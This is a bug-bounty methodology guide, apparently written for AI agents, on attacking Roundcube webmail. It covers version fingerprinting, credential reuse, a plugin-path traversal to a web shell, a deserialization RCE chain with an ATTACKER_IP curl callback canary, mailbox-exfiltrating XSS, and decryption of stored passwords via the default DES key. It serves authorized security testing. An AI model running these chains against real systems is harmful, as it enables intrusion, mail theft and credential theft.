---
technology: "Roundcube"
kind: bug-bounty-methodology
audience: ai-agent
family: web-platforms
version: "1.1"
source: "field methodology + upstream advisories (see provenance); FastAPI-standard enrichment pass 2026-12-03"
last-refresh: 2026-12-03
status: thin
provenance: "field-grounded (real deployments: CVE-2020-12640 against a 1.4.2 install versioned by release-date inference, payload staged in an upload-writable shared path, included via a Burp-modified /installer request; CVE-2024-42009 delivered through a front-end contact form whose recipient and content the attacker controls (IDOR), the XSS payload POSTing victim mailbox contents to an attacker listener; /etc/shadow cracks from the mail host replayed into the webmail; docker-socket recon of a loopback-published roundcubemail container) + upstream-verified (NVD/Debian CVE-2020-12640: <1.2.10, <1.3.11, <1.4.4, fix commit 814eadb; cve.org + SonarSource blog + 1.5.8/1.6.8 release notes for CVE-2024-42009/-42008/-42010; defaults.inc.php at tag 1.4.2 and master for db_dsnw, des_key, enable_installer, display_product_info, smtp_user/smtp_pass, useragent). Thin unit — CVE ranges and config facts are upstream-verified, chains are field-shown. Companion overview: [[roundcube|Roundcube]]. Pass 2 new-unit wave B, 2026-11-12. Pass 3 enrichment 2026-12-03 (FastAPI-standard): added the current-year marquee technique CVE-2025-49113 (post-auth session-object deserialization RCE, CISA KEV / actively exploited — vendor advisory roundcube.net 2025-06-01 + OffSec write-up for the _from → rcube_session::append() → reload() → session_decode() → Crypt_GPG_Engine::_closeIdleAgents() proc_open gadget chain and the 1.6.11 is_simple_string() fix, commit 0376f69; range cross-checked GitLab advisory DB + Debian tracker: <1.5.10 and 1.6.0–1.6.10, fixed 1.5.10/1.6.11). Added 2026 advisory rows from roundcube.net release notes (1.6.16/1.7.1: pre-auth SQLi in virtuser_query plugin, SVG-animate HTML-sanitizer bypass, redis/memcache pre-auth arbitrary file delete; 1.6.17/1.7.2: CVE-2026-54432 attachment-MIME stored XSS, CVE-2026-54433 zero-click plain-text stored XSS). CVE-2024-42009/-42008/-42010 ranges re-verified against SonarSource + Help Net Security + Debian tracker (≤1.5.7 / ≤1.6.7, fixed 1.5.8/1.6.8; CVE-2024-42009 later flagged exploited by CERT Polska). Added where-the-money triage table, VULNERABLE/SECURE PHP code pairs, noise/scope discipline, current-year CVE quick table, falsifiable-claims closeout, and a References verification trail. No prior content, table, or command block removed."
---

# Roundcube bug bounty methodology

Target model: Roundcube 1.x–1.6.x on Apache/Nginx + PHP, often the
`webmail.example.com` vhost of an org mail stack (Postfix/Dovecot-adjacent),
SQL backend named by `config/config.inc.php`. Authorization for testing
assumed.

Scope discipline: Roundcube-product surface. The IMAP/POP3/SMTP servers behind
it are separate units ([[pop3|pop3]], [[smtp|smtp]]); generic PHP bugs belong
elsewhere. Mail-credential reuse *between* those layers is in scope here.

Everything below is single-request, low-volume, evidence-oriented: written
authorization assumed, destructive and state-changing actions explicitly gated,
and the default login throttle (`login_rate_limit`, three failed attempts per
minute) respected rather than fought. Each technique ends with the evidence to
capture and how to report it.

## Where the money is (triage priority)

Work top-down on a fresh Roundcube target. Version is the gate: fingerprint
first (Phase 0), then pick the row your version sits in.

| Priority | Class | Roundcube shape | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | Session-object deserialization RCE (CVE-2025-49113) | `_from` GET param → `rcube_session` unserialize → `Crypt_GPG_Engine` gadget → `proc_open` | no — any valid login (and webmail creds are cheap; Phase 1) | Code execution as the web user |
| 2 | Plugin-name file inclusion (CVE-2020-12640) | `../` in the plugin list, installer-fed | yes (installer or any plugin-list vector) | LFI → web shell |
| 3 | Mail-credential passthrough | IMAP = SMTP = webmail = (often) shell password | n/a | Lateral movement across the whole mail stack |
| 4 | Message-render XSS family (CVE-2024-42009/-42008/-42010; CVE-2026-54432/-54433) | crafted email, some zero-click on view | crafted email | Full mailbox theft, reset-link harvest |
| 5 | Config/secret loot (`des_key`, `db_dsnw`) | default DES key + session table → parked IMAP passwords | post-auth / host-side | Decrypt stored IMAP credentials |
| 6 | Pre-auth edges (2026: virtuser_query SQLi, redis/memcache file-delete) | plugin/session boundaries | yes | DB read / arbitrary file delete |
| 7 | Leftover installer, version stamps, info disclosure | `installer/`, `CHANGELOG`, outgoing `User-Agent` | yes | Version pin + config exposure |

Priorities 1–2 are your fastest paths to code execution and gate on version;
3–5 are the mail-stack payout even on a fully patched build; 6–7 round out
coverage. The CVE-specific ranges are in the table below.

## Triage table (upstream-verified ranges)

| Family | Affected | Pre-auth? | Payoff |
|---|---|---|---|
| **CVE-2025-49113 session-object deserialization RCE** (CISA KEV, exploited) | <1.5.10, 1.6.0–1.6.10 (fixed 1.5.10/1.6.11) | **no — any valid login** (CVSS 9.9, PR:L) | Remote code execution as the web user |
| CVE-2020-12640 plugin-name file inclusion | 1.2.0–<1.2.10, 1.3.0–<1.3.11, 1.4.0–<1.4.4 (fixed 1.4.4/1.3.11/1.2.10) | yes (installer or any path feeding the plugin list) | Local file include → web shell |
| CVE-2024-42009 message-body desanitization XSS (later exploited, CERT Polska) | through 1.5.7, 1.6.0–1.6.7 (fixed 1.5.8/1.6.8) | crafted email to victim | Steal and send victim's mail |
| CVE-2024-42008 attachment-serving XSS | same research window | crafted email | Session/mailbox access |
| CVE-2024-42010 CSS remote-content leak | same research window | crafted email | Read remote content as victim |
| CVE-2026-54433 zero-click plain-text stored XSS | ≤1.6.16 / ≤1.7.1 (fixed 1.6.17/1.7.2) | crafted email, fires on view | Mailbox access on current builds |
| CVE-2026-54432 attachment-MIME stored XSS (validation-warning page) | ≤1.6.16 / ≤1.7.1 (fixed 1.6.17/1.7.2) | crafted email | Mailbox access on current builds |
| 2026-05 batch (vendor advisory; downstream CVE mapping varies) — pre-auth SQLi in `virtuser_query`, SVG-`<animate>` sanitizer bypass, redis/memcache pre-auth file delete | <1.6.16 / <1.7.1 (fixed 1.6.16/1.7.1) | several pre-auth | DB read, HTML injection, arbitrary file delete |

Current-year weighting: CVE-2025-49113 is the single most valuable row — a
post-auth RCE that was in CISA's Known Exploited Vulnerabilities catalog within
weeks of disclosure, and it sits in the version band most production installs
were on through 2025. The 2026 XSS pair (CVE-2026-54432/-54433) keeps the mail-
theft class alive on otherwise-current 1.6.x/1.7.x builds. The older rows
(2020/2024) remain live because Roundcube installs age in place.

## Phase 0 — Fingerprint and version hunt

The login page hides the version by default (`display_product_info: 1` =
name only). Version sources, cheapest first:

```bash
curl -s https://webmail.example.com/ | grep -i 'title\|generator'
#   <title>Example Webmail :: Welcome to Example Webmail</title>   ← product_name, rebranded
curl -si https://webmail.example.com/installer/index.php | head
curl -s https://webmail.example.com/CHANGELOG | head
curl -s https://webmail.example.com/README.md | head
```

- `installer/` present at all is itself a finding: upstream defaults
  `enable_installer` to false with a "CAN EXPOSE SENSITIVE CONFIG DATA"
  warning — an install that still answers did not clean up the tree.
- Sent-mail `User-Agent`/`X-Mailer`: the 1.x line stamped
  `Roundcube Webmail/<version>` on outgoing mail by default (verified at the
  1.4.2 tag; current releases ship no default) — any message written by the
  org's users versions the install.
- **Release-date inference** (field-proven): when nothing leaks, correlate
  deployment evidence — file timestamps on an exposed file-management system,
  "the webmail is new" chatter in leaked mail — against the Roundcube release
  timeline to bracket the version, then test the CVEs that fit.
- With any account: Settings → About prints the version.

Expected-output read on the cheap checks:

```bash
curl -s https://webmail.example.com/CHANGELOG.md | head -1
#   == 1.6.10 ==          ← exact version, the cleanest possible pin
curl -s -o /dev/null -w '%{http_code}\n' https://webmail.example.com/installer/
#   200                   ← installer left in the tree: finding on its own, and a pin vector
```

**Version → technique decision point** (the whole triage hinges on this):

- `< 1.5.10` or `1.6.0–1.6.10` → CVE-2025-49113 is in range: get any login (Phase 1)
  and go to the deserialization phase first — fastest code execution.
- `< 1.4.4` (and `< 1.3.11` / `< 1.2.10` on the old branches) → CVE-2020-12640
  plugin inclusion is in range: Phase 2.
- `≤ 1.5.7` or `≤ 1.6.7` → the 2024 message-render XSS family; `≤ 1.6.16` / `≤ 1.7.1`
  → the 2026 XSS pair. Either makes Phase 3 one crafted email.
- Fully current (≥ 1.6.17 / ≥ 1.7.2 with a changed `des_key`) → the product itself
  is hardened; pivot to the mail-credential web (Phase 1) and host-side loot (Phase 4).

Evidence to capture: the exact version string and the source you pulled it from
(CHANGELOG line, `User-Agent` header from a real outgoing message, Settings →
About screenshot), plus the `installer/` status code. One line in the report:
"version X.Y.Z confirmed via <source>, placing it in the CVE-NNNN-NNNNN window."

## Phase 1 — Credential context (the mail-cred reuse web)

Roundcube authenticates against IMAP and sends via SMTP reusing the same
password (`smtp_user '%u'`, `smtp_pass '%p'` defaults). Consequences:

- A webmail password is valid on IMAP submission paths, [[pop3|pop3]] and
  [[smtp|smtp]] services, and — as field practice keeps showing — on the
  mailbox owner's shell account. Test everywhere at once.
- The reverse holds: cracks from the mail host (`/etc/shadow` after a local
  root) or from an adjacent app replay straight into the webmail login.
- `login_rate_limit` defaults to three failed attempts per minute — spray
  slowly or not at all; prefer one good credential from elsewhere.

**Why this phase comes before the exploits**: CVE-2025-49113 needs only *a*
valid session, not the victim's. Any single working mail credential — one crack
from an adjacent host, one reused password, one test account the program grants
— turns the post-auth RCE into an effectively unauthenticated one. Spend effort
here getting one good login before touching Phase 2A.

Validate a candidate credential across the stack with one probe each (no
spraying):

```bash
# webmail login itself — a 302 to ?_task=mail (not a re-render of the login form) = valid
curl -s -i -c cj.txt https://webmail.example.com/?_task=login\&_action=login \
  --data-urlencode '_user=alice@example.com' --data-urlencode '_pass=REDACTED' | head -1
# same credential on IMAP submission / SMTP — see [[pop3|pop3]] / [[smtp|smtp]] units for the openssl s_client AUTH handshake
```

Evidence to capture: which services the one credential authenticated against
(webmail / IMAP / SMTP / shell), captured as a single success line each — this
is the "credential passthrough" finding and the precondition note for Phase 2A.
Never log the cleartext password into the report; reference it as redacted.

## Phase 2 — CVE-2020-12640: plugin-name file inclusion (pre-1.4.4)

Root cause (upstream advisory): the plugin API builds an include path from the
plugin name without traversal checks — a name containing `../` includes an
arbitrary local PHP file, code execution if you control any file content on
disk. Delivery on a stock install runs through the installer's settings form,
which submits plugin toggles as `_plugin_<name>` parameters:

```
POST /installer/index.php?_step=2   (intercept and edit the plugin fields)
_plugin_../../../../../../dev/shm/payload=
```

Field-proven mechanics (match these or the include fails):

- The include resolves under `plugins/` with the payload name completing a
  path — an observed resolution:
  `/var/www/html/roundcube/plugins/../../../../../../dev/shm/payload/../../../../../../dev/shm/payload.php`
  → `/dev/shm/payload.php`.
- **Every intermediate directory in the traversal must exist**: stage a
  directory and a same-basename `.php` file (e.g. `payload/` and
  `payload.php`) in a path the web user can write — the field chain used a
  shared memory path another app uploaded into.
- Requirement chain: (1) version < 1.4.4, (2) `installer/` reachable or another
  vector that feeds the plugin list, (3) any file-write/upload primitive into
  an includable location. Missing (3)? Hunt one on sibling vhosts first.
- Read the error log after a failed attempt (`logs/` under the install root if
  reachable) — it prints the resolved include path, which turns guesswork into
  arithmetic.

Root cause as a code pair (conceptual — the plugin name becomes a filesystem path):

```php
// VULNERABLE (<1.4.4): the plugin name is concatenated into an include path
// with no character check — rcube_plugin_api::load_plugin()
$fn = "$dir/plugins/$plugin_name/$plugin_name.php";   // $plugin_name = "../../../../dev/shm/payload"
include $fn;                                            // includes /dev/shm/payload.php

// SECURE (1.4.4, fix commit 814eadb): reject names that are not plain tokens
if (!preg_match('/^\w+$/', $plugin_name)) {
    rcube::raise_error("Invalid plugin name: $plugin_name", ...);
    return false;                                      // traversal can never reach include()
}
```

Evidence to capture: the single crafted `/installer/index.php?_step=2` request
with the `_plugin_` field, the resolved include path from the error log, and a
*benign* proof that the include fired (a payload `.php` that writes a timestamped
marker or calls back to `ATTACKER_IP`, never a destructive command). Report the
version, the upload primitive used to stage the file, and the one request that
triggered inclusion. Gate any interactive web shell behind explicit sign-off —
staging the file and proving execution once is the finding.

## Phase 2A — CVE-2025-49113: session-object deserialization RCE (post-auth, <1.5.10 / 1.6.0–1.6.10)

The highest-value current-year bug and the one to reach for the moment you have
any login on an in-range build. It was added to CISA's Known Exploited
Vulnerabilities catalog after in-the-wild use and rates CVSS 9.9 (`PR:L` — one
low-privilege session is the only precondition).

Root cause (vendor advisory + OffSec write-up): the settings upload action takes
a `_from` GET parameter, strips an `add-`/`edit-` prefix and dots, and uses the
result as a session key. That value flows into `rcube_session::append()`, which
calls `reload()` → `session_decode()`. Roundcube's custom session
serialize/unserialize splits entries on `|` and mishandles the `!` character, so
an attacker who controls `_from` (and the multipart `filename` carrying the
second half of the payload) injects a serialized PHP object into the session
decode. The gadget is `Crypt_GPG_Engine`: its `_closeIdleAgents()` runs
`proc_open($this->_gpgconf . ' --kill gpg-agent', ...)`, and `_gpgconf` is an
attacker-controlled private member — so deserializing the object executes an
attacker command.

```php
// VULNERABLE (≤1.6.10): _from is used as a session key with no allowlist,
// and reload() unserializes attacker-influenced session data
$from = rcube_utils::get_input_string('_from', rcube_utils::INPUT_GET);
$type = preg_replace('/(add|edit)-/', '', $from);     // no character allowlist
$type = str_replace('.', '-', $type);
$rcmail->session->append($type . '.files', $id, $attachment);
//                 └─ append() -> reload() -> session_decode() -> object instantiation

// SECURE (1.6.11, fix commit 0376f69): reject _from that is not a simple string
if (!rcube_utils::is_simple_string($from)) {          // preg_match('/^[\w.-]+$/i', $input)
    // "The URL parameter \"_from\" contains disallowed characters and the request is thus rejected."
    return;
}
```

Preconditions — confirm all three before sending anything:

1. **Version in range**: `< 1.5.10` or `1.6.0–1.6.10` (Phase 0 pin). On 1.6.11 /
   1.5.10+ the `is_simple_string()` guard rejects the payload with a visible
   "disallowed characters" message — that rejection string *is* your negative result.
2. **A valid session**: log in with any credential from Phase 1 and keep the cookie.
3. **The gadget class is loadable**: `Crypt_GPG` ships with Roundcube; the
   `proc_open` sink is guarded by `is_executable($this->_gpgconf)`, so your
   command string must be constructed to satisfy that path (the public PoC uses a
   `;#`-style suffix to keep the leading token executable).

Non-destructive probe shape (do **not** weaponize with a destructive command):

```bash
# Logged-in session in cj.txt from Phase 1. The real request is a multipart POST to
# _task=settings&_action=upload with a crafted _from (serialized object) and a
# filename carrying the payload tail. Prove execution with a BENIGN canary only:
#   _gpgconf -> "curl http://ATTACKER_IP/49113-$(hostname);#"   (callback, no damage)
# then watch ATTACKER_IP's listener for the single hit.
```

Evidence to capture:

- The confirmed version (in-range) and the authenticated session used.
- The **one** crafted upload request (headers + the `_from` value and multipart
  body), redacted of the live session token.
- The single benign callback/marker proving code execution (one HTTP hit from the
  target, or one timestamped file), with its timestamp lined up against the request.
- On a patched target: the "disallowed characters" rejection body, recorded as the
  negative result.

Scope discipline: the sink is `proc_open` — it runs your command *immediately* on
decode, so there is no safe "accidental" payload. Use one benign canary, one
request, no loops. Any interactive shell, persistence, or follow-on command is a
separate, explicitly-authorized step. Do not script this across hosts.

## Phase 3 — CVE-2024-42009: mailbox-stealing XSS (≤1.5.7 / ≤1.6.7)

The bug (upstream advisory + researcher write-up): `message_body()` in
`program/actions/mail/show.php` post-processes already-sanitized HTML and can
be broken out of — a crafted message executes script in the victim's webmail
origin when they view it. Exploitation is a delivery problem, not a bug
problem:

- **Direct**: send the crafted HTML mail to the victim from any mailbox the
  org will render (external sender allowed unless filtered).
- **Front-end relay** (field chain): an internal application whose contact
  form controls both `recipient` and body content-type — an IDOR that lets you
  inject mail *into* the org as a trusted internal sender. Recipient plus
  HTML body is exactly what the XSS needs; the same relay then receives the
  payload's POST-back.
- **Payload shape** (field-proven): JavaScript that reads the victim's message
  list/thread, POSTs the HTML to an attacker HTTP listener, and parses sender
  addresses out of the response markup (the `rcmContactAddress` classes);
  keep it self-contained — one view, one fetch, one POST.
- **What the mailbox pays**: password-reset links for every internal system
  (field chain: a reset link read mid-mail unlocked a protected dashboard),
  credentials in threads, internal hostnames — mail access escalates better
  than shell on the webmail box itself.
- Cover siblings in the same sweep: CVE-2024-42008 (non-HTML/SVG attachment
  serving) and CVE-2024-42010 (CSS-driven remote-content access) share the
  version window and the delivery machinery.

**Current-year XSS (keeps this phase alive on patched-for-2024 builds)**: the
2024 family is fixed by 1.5.8/1.6.8, but the message-render XSS class recurs.
On builds `≤ 1.6.16` / `≤ 1.7.1`:

- **CVE-2026-54433 — zero-click stored XSS in plain-text rendering**: fires when
  the victim merely *views* a crafted message, no HTML part and no interaction
  required. This is the highest-value delivery shape in the class — one email,
  no click. Fixed 1.6.17/1.7.2.
- **CVE-2026-54432 — stored XSS via unescaped attachment MIME type** on the
  attachment-validation warning page: the payload rides the MIME type and
  executes when the warning page renders. Fixed 1.6.17/1.7.2.
- The 2026-05 batch (1.6.16/1.7.1) also closed an HTML-sanitizer CSS-injection
  bypass via SVG `<animate attributeName="style">` and a remote-image-blocking
  bypass via CSS `var()` — both reachable through a crafted email, both worth a
  probe on `< 1.6.16`.

Match the payload to the version window (Phase 0): send the 2024 desanitization
breakout on `≤ 1.6.7`, the zero-click plain-text payload on `≤ 1.6.16`.

Evidence to capture: the single crafted email (full source, `.eml`), sent to a
mailbox **you control or an in-scope test account** — never the org at large; a
screenshot or DOM capture of the script executing in the webmail origin; and the
one callback line at your listener showing the exfil fired. Report the version,
the exact message source, and the one exfil request. Do not mail payloads to
real users without explicit authorization naming the recipients.

## Phase 4 — Post-auth and host-side loot

- Any account → enumerate identities, search the mailbox for creds, check
  Settings → About for the exact version, and read `identities` for the org's
  address map.
- On the host, read `config/config.inc.php` first:
  `$config['db_dsnw'] = 'mysql://user:pass@host/db';` (default
  `mysql://roundcube:@localhost/roundcubemail`) and `$config['des_key']`.
  An unchanged 1.x default key (`rcmail-!24ByteDESkey*Str`) plus the session
  table decrypts parked IMAP passwords.
- `$config['plugins']` names the attack surface extensions actually load
  (password changers, ZIP downloaders, attachments plugins) — plugin CVEs are
  per-name, so this line gates them. A loaded `virtuser_query` on `< 1.6.16` is
  the 2026 pre-auth SQLi surface; `enigma`/`Crypt_GPG` on disk is what makes the
  Phase 2A gadget chain loadable.

The DES key is the loot that converts config read into live mail credentials:

```php
// VULNERABLE — the shipped default key, never rotated
$config['des_key'] = 'rcmail-!24ByteDESkey*Str';   // 1.4-era default
// Roundcube encrypts the IMAP password into its session store with this key;
// an unchanged default + a read of the session table decrypts parked passwords.

// SECURE — a unique 24-byte key per deployment (the installer warns to set one)
$config['des_key'] = '<24 random bytes, unique per install>';
```

Evidence to capture: the `des_key` value (note whether it matches the shipped
default — that comparison is the finding, not the key bytes themselves), the
`db_dsnw` DSN with credentials redacted, and — if you decrypt a session password
— a single redacted proof rather than a dump of the session table. Report config
reads as "default DES key present, enabling session-password decryption,"
without pasting mailbox contents.

## Phase 5 — Containerized deployments

Field shape: `roundcube/roundcubemail` published `127.0.0.1:8000->80/tcp`
beside a mailserver container holding 25/110/143/587/993/995 on loopback —
found via the Docker socket from a compromised neighbor (see [[docker|Docker]]).

- Such a webmail is invisible externally: enumerate from inside (docker exec,
  a proxy through the compromised container, or the panel that reads docker
  state). Add `:8000`-style loopback ports to internal scan lists.
- The image is a stock upstream build — assume current Roundcube with default
  config; the bugs live in what fronts it (mailserver auth, the exposed
  socket) rather than the app version. But a stock image also means a *default
  `des_key`* and an *in-range Roundcube version*: pin the tag (`docker inspect`
  or the CHANGELOG inside the container) and run it through the Phase 0 decision
  point — a loopback 1.6.9 is still a CVE-2025-49113 target once you have a login.

Evidence to capture: the `docker ps`/inspect line showing the loopback publish,
the image tag, and how you reached the port (exec, proxy, panel) — enough that a
reader can see the service was real and internal-only.

## Noise and scope discipline (what NOT to do at volume)

Roundcube findings are single-request by nature; volume here is pure risk with
no added signal.

- **Login throttle is real**: `login_rate_limit` defaults to three failed
  attempts per minute. Credential *spraying* against the webmail login trips it,
  locks the signal, and is noisy. Prefer one credential from elsewhere (Phase 1);
  never run a stuffing list against it unless the program explicitly permits and
  monitors it.
- **The deserialization sink executes immediately**: CVE-2025-49113's `proc_open`
  runs on decode. One benign canary, one request. Never a destructive command,
  never a loop, never fleet-wide scripting.
- **XSS goes to accounts you own**: deliver crafted emails to a test mailbox or an
  in-scope address, not to the organization's real users. One `.eml`, one view.
- **Pre-auth file-delete / SQLi edges are destructive or stateful**: the 2026
  redis/memcache "arbitrary file delete" and `virtuser_query` SQLi are not
  fire-and-forget. Prove reachability with the least-harmful probe and stop; do
  not enumerate a database or delete files to "confirm."
- **Reading the installer is fine; running it is not**: `installer/` reachability
  and its config echo are the finding. Do not click through the setup wizard's
  database or write steps on a live install.
- **Don't fingerprint at volume**: a handful of curl requests pins the version.
  Directory-brute-forcing the whole webroot adds nothing the CHANGELOG/About page
  already gave you.

## Current-year CVE quick table (verified)

Weighted to live techniques; older rows get one line of context.

| Version window | CVE / advisory | Problem (attacker view) | Pre-auth? | Fixed |
|---|---|---|---|---|
| <1.5.10, 1.6.0–1.6.10 | **CVE-2025-49113** | `_from` → session unserialize → `Crypt_GPG_Engine` `proc_open` gadget = RCE. CISA KEV, exploited in the wild, CVSS 9.9. Fix adds `is_simple_string()` allowlist (commit 0376f69) | **post-auth, any login** | 1.5.10 / 1.6.11 |
| ≤1.6.16 / ≤1.7.1 | CVE-2026-54433 | Zero-click stored XSS in plain-text rendering — fires on view, no click | crafted email | 1.6.17 / 1.7.2 |
| ≤1.6.16 / ≤1.7.1 | CVE-2026-54432 | Stored XSS via unescaped attachment MIME type on the validation-warning page | crafted email | 1.6.17 / 1.7.2 |
| <1.6.16 / <1.7.1 | 2026-05 batch (vendor advisory; downstream IDs incl. CVE-2026-48842/-48848/-48849) | Pre-auth SQLi in `virtuser_query` (preg_replace backslash bypass); HTML-sanitizer CSS-injection bypass via SVG `<animate>`; pre-auth arbitrary file delete via redis/memcache session poisoning; SSRF via local-address URLs; LDAP `autovalues` code injection | several pre-auth | 1.6.16 / 1.7.1 |
| ≤1.5.7 / ≤1.6.7 | CVE-2024-42009 / -42008 / -42010 | Message-render XSS family: desanitization breakout, attachment serving, CSS remote-content leak. CVE-2024-42009 later flagged exploited (CERT Polska) | crafted email | 1.5.8 / 1.6.8 |
| <1.2.10 / <1.3.11 / <1.4.4 | CVE-2020-12640 | *(older-than-1y, one line)* Plugin-name path traversal → LFI → web shell; fix commit 814eadb adds a `^\w+$` name check | yes | 1.2.10 / 1.3.11 / 1.4.4 |

Audit the *deployed* version, not a repo or a banner: distro and control-panel
packages (Debian, cPanel, Plesk) lag upstream and backport selectively, so pin
from the running install (Phase 0) and confirm the fix is actually present
(`is_simple_string()` rejection for 49113; the `^\w+$` plugin check for 12640)
rather than trusting a version string alone.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. A claim you attacked and could
not break is evidence; a ticked checklist is not. For each, record the method,
the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The version sits in an RCE/LFI window | banner, outgoing `User-Agent`, `installer/`, CHANGELOG all absent **and** Settings → About shows ≥ 1.6.11 (or ≥ 1.4.4 on old branches) |
| A valid login yields code execution (CVE-2025-49113) | a crafted `_from` is rejected with the "disallowed characters" message (`is_simple_string()` present) |
| `installer/` is reachable and echoes config | `/installer/` returns 404/403 on every casing and the tree carries no leftover setup files |
| A crafted email executes script on view | the payload renders inert across every XSS window the version falls in (2024 and 2026) |
| Webmail creds replay onto IMAP / SMTP / shell | each service rejects the one credential you tested |
| `des_key` is the shipped default | a config read shows a unique 24-byte key (or config is unreadable and you say so) |
| A pre-auth edge (SQLi / file-delete) is live | the `virtuser_query` and session-poisoning probes are rejected on the pinned version |

The one claim you can rarely close from outside: the exact patch level when the
version is fully hidden and you have no account. Name it as residual risk — "the
install may sit in the CVE-2025-49113 window; could not confirm without a login
or a version leak" — rather than asserting either way.

## Decision points

- Version in the CVE-2025-49113 window + any valid login → Phase 2A first
  (fastest, highest-value code execution; credentials from Phase 1 make it
  effectively pre-auth).
- Version ≤ pre-1.4.4 window + installer present + any upload path → Phase 2
  (fastest shell).
- Modern version but org uses webmail heavily → Phase 3 delivery engineering;
  hunt IDOR/mail-injection front-ends that make it one-step.
- Have creds from anywhere else → log in first (Phase 1 says they likely
  work), then decide between mailbox mining and host-side Phase 4.
- Loopback binding found → Phase 5 before anything; external-surface
  conclusions are wrong until you've enumerated from inside.

## Tool mapping (in prose)

curl and jq for the fingerprint endpoints; Burp Suite to intercept and edit
the installer request (the `_plugin_` fields), the CVE-2025-49113 multipart
upload (the `_from` serialized object and the payload-bearing `filename`), and
contact-form POSTs; a tool to build the Roundcube custom-session serialized
object for the deserialization payload (the public PoC constructs it directly —
use a benign canary command only); a plain HTTP listener (python http.server or
a small Flask app) to receive the XSS POST-back and the RCE callback; hashcat
with rockyou for shadow/webmail credential round-trips; the mysql client against
`db_dsnw` to read the session table for `des_key` decryption; docker CLI/inspect
against a reachable socket for container recon and tag pinning.

## References

Verification trail — URLs actually consulted for this enrichment pass
(2026-12-03). CVE-2020-12640 ranges and the config defaults were upstream-
verified in prior passes (NVD/Debian; `defaults.inc.php` at tags 1.4.2 and
master) and are unchanged here.

- Roundcube vendor advisory, 1.6.11 / 1.5.10 (CVE-2025-49113) — https://roundcube.net/news/2025/06/01/security-updates-1.6.11-and-1.5.10
- OffSec, CVE-2025-49113 technical write-up (`_from` → `rcube_session::append`/`reload`/`session_decode`, `Crypt_GPG_Engine::_closeIdleAgents` `proc_open` gadget, 1.6.11 `is_simple_string()` fix, commit 0376f69) — https://www.offsec.com/blog/cve-2025-49113/
- GitLab Advisory Database, CVE-2025-49113 (affected: < 1.5.10, 1.6.0–1.6.10) — https://advisories.gitlab.com/pkg/composer/roundcube/roundcubemail/CVE-2025-49113/
- Debian security tracker, CVE-2025-49113 (fixed packages) — https://security-tracker.debian.org/CVE-2025-49113
- Roundcube vendor advisory, 1.6.16 / 1.7.1 (2026-05 batch: pre-auth `virtuser_query` SQLi, SVG `<animate>` sanitizer bypass, redis/memcache pre-auth file delete, SSRF, LDAP `autovalues` code injection) — https://roundcube.net/news/2026/05/24/security-updates-1.6.16-and-1.7.1
- Roundcube vendor advisory, 1.6.17 / 1.7.2 (CVE-2026-54432 attachment-MIME stored XSS; CVE-2026-54433 zero-click plain-text stored XSS) — https://roundcube.net/news/2026/07/05/security-updates-1.6.17-and-1.7.2
- SonarSource, "Government emails at risk" — CVE-2024-42009/-42008/-42010 (ranges ≤ 1.5.7 / ≤ 1.6.7, fixed 1.5.8/1.6.8) — https://www.sonarsource.com/blog/government-emails-at-risk-critical-cross-site-scripting-vulnerability-in-roundcube-webmail/
- Help Net Security, CVE-2024-42009 / CVE-2024-42008 impact and ranges — https://www.helpnetsecurity.com/2024/08/07/cve-2024-42009-cve-2024-42008/
- Debian security tracker, CVE-2024-42009 — https://security-tracker.debian.org/tracker/CVE-2024-42009
- NVD, CVE-2020-12640 (plugin-name traversal; fix commit 814eadb) — https://nvd.nist.gov/vuln/detail/CVE-2020-12640
